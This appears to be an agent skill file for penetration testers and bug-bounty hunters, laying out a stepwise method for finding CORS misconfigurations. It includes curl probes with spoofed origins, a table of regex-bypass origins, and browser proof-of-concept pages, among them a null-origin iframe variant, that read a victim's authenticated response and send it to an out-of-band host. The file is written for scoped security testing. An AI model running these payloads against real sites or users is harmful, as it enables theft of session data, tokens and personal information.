---
name: hunt-cors
description: 'Hunts CORS misconfiguration on web apps, SPAs, and APIs — any endpoint that
  emits Access-Control-* headers. Covers origin reflection with credentials (the classic
  reflect-any-origin + Access-Control-Allow-Credentials:true read), null-origin trust via
  sandboxed iframes, trusted-subdomain regex bypasses (unanchored/missing-$, unescaped-dot,
  missing-separator, prefix-only), preflight (OPTIONS) method/header gating bypass, and
  postMessage origin-check weaknesses. Severity hinges on a browser-proven credentialed
  cross-origin read of sensitive authed data — curl header-diffing is never proof. Use when
  testing /api/me, /api/tokens, /api/csrf, /wp-json/* or any cookie-authed JSON endpoint, or
  validating an Origin-reflection candidate. Activates for Access-Control-Allow-Origin,
  ACAC:true, Origin: null, evil.com reflection, WordPress REST API CORS, and preflight OPTIONS.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- CORS
- web-application
- origin-reflection
- credential-theft
- null-origin
- preflight
- postMessage
- bug-bounty
- ATT&CK-T1190
- OWASP-A05
- CWE-942
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
owasp:
- A05:2021-Security-Misconfiguration
related_skills:
- hunt-xss
- hunt-csrf
- hunt-subdomain
---
# Hunt: Cross-Origin Resource Sharing (CORS) Misconfiguration

## When to Use

Use this skill when the target emits `Access-Control-*` response headers on any endpoint that
returns authenticated data — single-page-app backends, JSON APIs, GraphQL, and CMS REST APIs
(WordPress `/wp-json/*` is endemic). A CORS bug lets an **attacker-controlled origin read a
victim's authenticated response cross-origin**, turning a page on `evil.com` into a reader of
the victim's PII, tokens, and CSRF secrets.

Value is highest where the endpoint (a) requires a session cookie and (b) returns PII, API
tokens, CSRF tokens, or financial data in the body. Priority targets:

- `/api/me`, `/api/profile`, `/api/session` — identity and session data
- `/api/tokens`, `/api/keys`, `/api/csrf`, `/api/account/settings` — secret material
- `/api/balance`, `/api/transactions` — financial data
- `/api/admin/*`, `/api/internal/*` — privileged surfaces
- WordPress REST (`/wp-json/wp/v2/users`, `/posts`, `/media`) — default configs reflect any
  origin with credentials, even behind a CDN/WAF, because the headers originate at the app layer

**Authorization:** only test targets covered by an explicit, written engagement scope. CORS
proof requires opening a browser PoC while logged into the target — confirm the account and
endpoints are in scope before exfiltrating any response body.

## Prerequisites

- A live, attacker-controlled web origin to host PoC HTML (any `https://` host you control).
- A valid session/cookie for the target (`$SESSION_COOKIE`) so you can test the credentialed path.
- `curl` and `httpx` for header triage; a real browser (Chromium/Firefox) for the actual proof.
- An out-of-band listener (Burp Collaborator / interactsh / oastify) to capture exfiltrated bodies.
- `corsy` / `nuclei` for fast triage only — every automated hit is a lead, never a finding.

## The Browser Gate (read first — non-negotiable)

**curl does NOT enforce CORS.** It will happily print a reflected `Access-Control-Allow-Origin`
header that a real browser would refuse to honor. **Every CORS finding requires a browser PoC
that reads the authenticated body from your attacker origin.** This is the grounding discipline.

Two browser rules kill most "findings" — check them BEFORE claiming anything:

- **`Access-Control-Allow-Origin: *` cannot be combined with credentials.** If the server returns
  `ACAO: *`, the browser refuses to expose the response to a `credentials: include` request. A
  wildcard-only endpoint is **not** credential-exploitable; it matters only if the data is
  sensitive *without* a session (rare → usually Informational/Low).
- **`Access-Control-Allow-Credentials: true` is meaningless on its own.** It matters only if
  `ACAO` reflects *your specific attacker origin* AND a credentialed cross-origin `fetch`
  returns a readable body. ACAC on a response that does not reflect your origin proves nothing.

**IS a finding:** a screenshot/console log showing the authed body read from `evil.com`.
**NOT a finding:** curl echoing a header; a `BLOCKED`/`TypeError` in the browser console.

## Workflow

### Step 1 — Discover CORS-enabled endpoints
Probe specific authenticated endpoints, not just `/`. CORS headers are frequently **absent on
root but present on API paths** (confirmed on real WordPress/WP Engine hosts):
```bash
while read url; do
  result=$(curl -s -D - -o /dev/null "$url" \
    -H "Origin: https://evil.com" -H "Cookie: $SESSION_COOKIE" | grep -i "access-control")
  [ -n "$result" ] && echo "=== $url ===" && echo "$result"
done < api-endpoints.txt

# bulk check across live hosts
cat live-hosts.txt | awk '{print $1}' | \
  httpx-toolkit -H "Origin: https://evil.com" -match-string "access-control-allow-origin"
```

### Step 2 — Test origin reflection and null-origin (the High cases)
Run a matrix of multiple origins against multiple endpoints — they can behave differently:
```bash
for origin in "https://evil.com" "null" "https://evil.com:443"; do
  for ep in "/api/me" "/wp-json/wp/v2/users" "/wp-json/wp/v2/users/1" "/api/tokens"; do
    echo "--- Origin: $origin on $ep ---"
    curl -s -D - -o /dev/null "https://$TARGET$ep" \
      -H "Origin: $origin" -H "Cookie: $SESSION_COOKIE" | grep -i "access-control"
  done
done
# VULNERABLE (High):  Access-Control-Allow-Origin: https://evil.com  +  ACAC: true
# NULL-ORIGIN trust:  Access-Control-Allow-Origin: null              +  ACAC: true
# NOT exploitable:    Access-Control-Allow-Origin: *   (browser blocks credentialed read)
```

### Step 3 — Subdomain / trusted-origin regex bypass
The right payload depends on **which** regex flaw the server has. Identify the class (see the
Bypass Reference table), then send the matching registerable origin. A bypass is real only if
the server reflects an origin **you can actually control** into `ACAO` with `ACAC: true`.
```bash
for ORIGIN in \
  "https://eviltarget.com" \
  "https://x.target.com.evil.com" \
  "https://target.com.evil.com" \
  "https://target.com%60.evil.com"; do
  RESULT=$(curl -s -D - -o /dev/null "https://$TARGET/api/me" \
    -H "Origin: $ORIGIN" -H "Cookie: $SESSION_COOKIE" | grep -i "access-control")
  echo "[$ORIGIN] -> ${RESULT:-no CORS}"
done
```
`evil.target.com` reflecting back is NOT a bug — it is an in-scope subdomain by design unless
you can actually take it over (then see hunt-subdomain).

### Step 4 — Preflight (OPTIONS) gating bypass
Non-simple requests (`PUT`/`DELETE`/`PATCH`, custom headers) trigger a preflight `OPTIONS`. If
the preflight reflects arbitrary methods/headers for your origin, a malicious origin can drive
state-changing writes that SameSite/CSRF tokens would otherwise block:
```bash
curl -s -D - -o /dev/null -X OPTIONS "https://$TARGET/api/account/email" \
  -H "Origin: https://evil.com" \
  -H "Access-Control-Request-Method: PUT" \
  -H "Access-Control-Request-Headers: x-custom-auth, content-type" | grep -i "access-control"
# VULNERABLE: ACAO reflects evil.com + ACAC:true + Allow-Methods: PUT + Allow-Headers: x-custom-auth
```
Always test the real GET/POST too — never assume the preflight result equals the real-request result.

### Step 5 — Browser PoC (the only thing that proves impact)
Host on `evil.com`, open while logged into the target. A readable body = the finding:
```html
<!doctype html><body><pre id="out"></pre>
<script>
fetch("https://TARGET/api/me", {credentials: "include"})
  .then(r => r.text())
  .then(d => {
    document.getElementById("out").innerText = d;                 // prove readable body
    fetch("https://OOB-ID.oastify.com/?d=" + encodeURIComponent(d)); // OOB evidence
  })
  .catch(e => document.getElementById("out").innerText = "BLOCKED: " + e);
</script></body>
```
If you see `BLOCKED`/a `TypeError`, the browser refused the read — not a valid finding regardless
of what curl showed.

### Step 6 — Null-origin PoC (sandboxed iframe emits `Origin: null`)
The inner document must lack `allow-same-origin` so its origin is opaque (`null`):
```html
<!doctype html><body>
<iframe sandbox="allow-scripts" srcdoc='
  <script>
    fetch("https://TARGET/api/me", {credentials: "include"})
      .then(r => r.text()).then(d => parent.postMessage(d, "*"));
  &lt;/script&gt;'></iframe>
<script>
window.addEventListener("message", e => {
  fetch("https://OOB-ID.oastify.com/?d=" + encodeURIComponent(e.data)); // null-origin read
});
</script></body>
```

### Step 7 — postMessage origin check
A separate class from HTTP CORS — impact is DOM-side. Find handlers that use `event.data`
without strictly validating `event.origin`:
```bash
grep -rEn "addEventListener\(['\"]message" ./ --include="*.js" | grep -v "\.origin"
# Flag weak checks: indexOf("target.com")>-1, endsWith("target.com"), startsWith("https://target")
```

### Step 8 — Chain
Reflect-any-origin + creds → read `/api/csrf` → forge state changes (hunt-csrf); preflight
allows arbitrary method → cross-origin authed `PUT`/`DELETE`; XSS or takeover on a trusted
subdomain → host the Step 5 PoC there for a reliable credentialed read.

## Bypass Reference

When the server trusts `*.target.com` via a regex, match the payload to the flaw class:

| Server regex (intends to trust `*.target.com`) | Flaw | Bypass origin that matches | Why |
|---|---|---|---|
| `^https?://.*\.target\.com$` | none (escaped dot + end-anchor) | no simple bypass | look for subdomain takeover instead |
| `^https?://.*target\.com$` | missing dot separator | `https://eviltarget.com` | `.*target\.com$` matches `eviltarget.com` |
| `^https?://.*\.target\.com` | missing end-anchor `$` | `https://x.target.com.evil.com` | matches a prefix; trailing `.evil.com` unconstrained |
| `^https?://target\.com` | prefix-only, no `$` | `https://target.com.evil.com` | matches the `target.com` prefix |
| `.*.target.com$` (dot **unescaped**) | `.` = any char | `https://evilXtarget.com`-style | unescaped dot widens the match |

Quick browser sanity check for the wildcard-vs-credentials rule:
```
ACAO: *        + credentials  =>  browser BLOCKS read  =>  not a credentialed finding
ACAO: <origin> + ACAC: true   =>  browser ALLOWS read  =>  the High case (browser-prove it)
```

Triage automation (leads only, never proof):
```bash
corsy -u https://$TARGET -t 10 --headers "Cookie: $SESSION_COOKIE"
nuclei -u https://$TARGET -t http/misconfiguration/cors/
```

## Validation Gate (before reporting)

Confirm all three — this is the grounding gate that separates a finding from a header diff:

1. **What can the attacker do now?** Show a **browser** screenshot/console log of the
   authenticated response body read from `evil.com`. A reflected header in curl is not
   exploitation. If the fetch throws/logs `BLOCKED`, you have nothing.
2. **What does the victim lose?** Tie the read to PII, API tokens, CSRF tokens, secrets, or
   financial data → often ATO. A readable `/api/health` is not a High; quantify the sensitive
   data exposed.
3. **Reproducible in 10 minutes from scratch?** Endpoint live, origin still reflected, the
   browser read fires reliably (not intermittently), and a second person can host the PoC and
   reproduce from a fresh logged-in session.

## Key Concepts

| Term | Definition |
|------|-----------|
| **ACAO** | `Access-Control-Allow-Origin` — which origin may read the response; the reflected/`null`/`*` value is the crux |
| **ACAC** | `Access-Control-Allow-Credentials: true` — only meaningful paired with a reflected specific origin |
| **Origin reflection** | Server echoes the request `Origin` header back into ACAO → any site reads authed data |
| **null origin** | `Origin: null` (from a sandboxed iframe / `data:` doc); trusting it + ACAC is exploitable |
| **Preflight** | The `OPTIONS` probe browsers send before non-simple requests; gates method/header reach |

## Tools & Systems

- **Real browser (Chromium/Firefox)** — the only reliable proof of a credentialed cross-origin read
- **Burp Collaborator / interactsh / oastify** — OOB capture of exfiltrated bodies for blind/headless evidence
- **curl + httpx** — fast header triage across many endpoints (leads, not findings)
- **corsy / nuclei** — automated reflection/null/preflight checks for triage only

## Common Pitfalls

- **Submitting curl header diffs as exploitation.** curl ignores CORS — a browser PoC is mandatory.
- **`ACAO: *` + credentials.** Browsers block the read; not a credentialed finding (Info at best).
- **`ACAC: true` alone.** Proves nothing without your reflected origin AND a successful body read.
- **Wrong payload for the regex class.** `target.com.evil.com` against an end-anchored escaped-dot
  regex does not match — match the payload to the flaw (Bypass Reference).
- **Calling `evil.target.com` reflection a bug.** It is in-scope by design unless you control it.
- **Testing only `/`.** CORS is often absent on root but present on `/wp-json/*` and `/api/*`.

## Related Skills & Chains

- **hunt-xss** — XSS on a CORS-trusted subdomain lets you run the Step 5 PoC from a trusted origin
  for a reliable credentialed read of CSRF tokens and PII.
- **hunt-csrf** — reading the victim's CSRF token via reflect-any-origin, or a preflight that
  authorizes arbitrary methods, enables cross-origin state changes that SameSite would block.
- **hunt-subdomain** — a dangling CORS-trusted subdomain → take it over → host the PoC
  there for a fully reliable credentialed read.
- Pairs with Hannibal's WordPress recon: WP Engine / default WordPress REST APIs reflect any
  origin with credentials — `/wp-json/wp/v2/users` is a high-signal first probe.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public bug-bounty
disclosures; see the source repo for the full report citations.*
